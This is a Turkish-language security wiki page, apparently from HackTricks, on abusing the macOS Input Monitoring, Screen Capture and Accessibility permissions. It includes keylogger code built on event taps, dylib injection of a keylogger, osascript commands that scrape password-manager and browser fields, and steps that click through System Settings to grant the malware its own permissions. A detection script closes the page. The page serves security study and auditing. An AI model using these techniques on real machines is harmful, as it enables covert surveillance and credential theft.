# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>macOS Giriş İzleme, Ekran Yakalama ve Erişilebilirlik Kötüye Kullanımı

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Birbiriyle ilişkili üç TCC hizmeti, uygulamaların kullanıcının masaüstü oturumunu nasıl gözlemleyip etkileşim kurabileceğini denetler:

| TCC Hizmeti | İzin | Yetenek |
|---|---|---|
| `kTCCServiceListenEvent` | **Giriş İzleme** | Sistem genelindeki tüm klavye ve fare olaylarını okuma (tuş kaydı) |
| `kTCCServicePostEvent` | **Giriş Enjeksiyonu** | Sanal klavye ve fare olayları enjekte etme |
| `kTCCServiceScreenCapture` | **Ekran Yakalama** | Ekran arabelleğini okuma, ekran görüntüsü alma, ekran kaydı yapma |
| `kTCCServiceAccessibility` | **Erişilebilirlik** | AXUIElement API'si aracılığıyla diğer uygulamaları kontrol etme, kullanıcı arayüzü öğelerini okuma |

Bu izinler macOS'taki **en tehlikeli birleşimi** oluşturur — bir araya geldiklerinde şunları sağlar:
- Her tuş vuruşunun eksiksiz kaydı (parolalar, mesajlar, kredi kartları)
- Görünür tüm içeriğin ekran kaydı
- Sanal giriş enjeksiyonu (düğmelere tıklama, iletişim kutularını onaylama)
- Fiziksel erişime eşdeğer tam GUI kontrolü

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>Giriş İzleme (kTCCServiceListenEvent)

### <span class="translation-source-anchor" id="how-it-works"></span>Nasıl Çalışır

macOS, süreçlerin Quartz olay sistemindeki giriş olaylarını yakalamasına olanak tanımak için **`CGEventTap` API'sini** kullanır. ListenEvent iznine sahip bir süreç, **her klavye ve fare olayını** hedef uygulamaya ulaşmadan önce veya sonra alan bir olay kancası oluşturabilir.<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>Yetkilendirilmiş İkili Dosyaları Bulma

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>Saldırı: Kod Enjeksiyonu Yoluyla Tuş Kaydı

ListenEvent iznine sahip bir ikili dosyada **kitaplık doğrulaması devre dışı bırakılmışsa** veya **DYLD ortam değişkenlerine izin veriliyorsa**, saldırgan CGEventTap kaydeden bir dylib enjekte edebilir:

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

Enjekte edilen dylib, hedefin ListenEvent TCC iznini devralır ve tüm tuş vuruşlarını yakalar.

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>Saldırı: Kimlik Bilgilerini Ele Geçirme

Gelişmiş bir tuş kaydedici, tuş vuruşlarını etkin uygulamayla ilişkilendirebilir:

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>Girdi Enjeksiyonu (kTCCServicePostEvent)

### <span class="translation-source-anchor" id="how-it-works-1"></span>Nasıl Çalışır

PostEvent izni, ListenOnly yerine **`kCGEventTapOptionDefault`** (olayları değiştirebilir/enjekte edebilir) seçeneğiyle bir olay yakalayıcısı oluşturulmasını sağlar.<sup>[[1]](#references)</sup> Bu, şunları mümkün kılar:

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>Saldırı: TCC İzin İstemlerini Otomatik Onaylama

PostEvent ile saldırgan, TCC izin iletişim kutularındaki **"İzin Ver" düğmesine tıklamayı taklit edebilir** :

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>Ekran Yakalama (kTCCServiceScreenCapture)

### <span class="translation-source-anchor" id="how-it-works-2"></span>Nasıl Çalışır

Ekran yakalama izni, görüntü arabelleğinin şu yöntemlerle okunmasını sağlar:
- **`CGWindowListCreateImage`** — herhangi bir pencereyi veya tüm ekranı yakalar
- **`ScreenCaptureKit`** (macOS 12.3+) — ekran içeriğini akış olarak iletmek için modern API<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** — donanım hızlandırmalı ekran yakalama

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>Ekran Yakalama İstemcilerini Bulma

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>Saldırı: OCR ile Kimlik Bilgilerini Yakalama

Enjekte edilmiş bir ekran yakalama süreci, düzenli aralıklarla kareleri yakalayıp parolaları OCR ile çıkarabilir:

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
> **macOS Sonoma** ile birlikte ekran yakalama, menü çubuğunda **kalıcı bir gösterge** görüntüler. Daha eski sürümlerde ekran kaydı tamamen fark edilmeden yapılabiliyordu. Ancak tek bir karenin kısa süreliğine yakalanması kullanıcıların dikkatinden kaçabilir.

### <span class="translation-source-anchor" id="attack-session-recording"></span>Saldırı: Oturum Kaydı

Sürekli ekran kaydı, kullanıcının oturumunun eksiksiz bir tekrarını sağlar:

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>Erişilebilirlik (kTCCServiceAccessibility)

### <span class="translation-source-anchor" id="how-it-works-3"></span>Nasıl Çalışır

Erişilebilirlik erişimi, **AXUIElement API** aracılığıyla diğer uygulamaların denetlenmesini sağlar.<sup>[[2]](#references)</sup> Erişilebilirlik iznine sahip bir süreç şunları yapabilir:

1. **Oku** herhangi bir uygulamadaki tüm kullanıcı arayüzü öğelerini (metin alanları, etiketler, düğmeler, menüler)
2. **Tıkla** düğmelere ve denetimlerle etkileşim kur
3. **Yaz** herhangi bir metin alanına metin
4. **Gezin** menülerde ve iletişim kutularında
5. **Topla** çalışan herhangi bir uygulamada görüntülenen verileri

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>Saldırı: TCC İzinlerini Kendine Verme

En tehlikeli erişilebilirlik kötüye kullanımı, **kendi kötü amaçlı yazılımına ek izinler vermek için Sistem Ayarları'nda gezinmektir**.<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>Saldırı: Uygulamalar Arası Veri Toplama

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>Saldırı: Otomatik Kullanıcı Eylemleri

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>Saldırı Zincirleri

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>Zincir: Girdi İzleme + Ekran Yakalama = Eksiksiz Gözetim

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>Zincir: Erişilebilirlik + PostEvent = Tam Uzaktan Denetim

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>Zincir: Erişilebilirlik → Kamera/Mikrofon İzinlerini Kendine Verme → Gözetim

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>Algılama ve Sayım

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Apple Geliştirici — Event Taps](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple Geliştirici — Accessibility API](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Apple Geliştirici — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — macOS'te sentetik olaylar ve kullanıcı arayüzü güvenliği](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
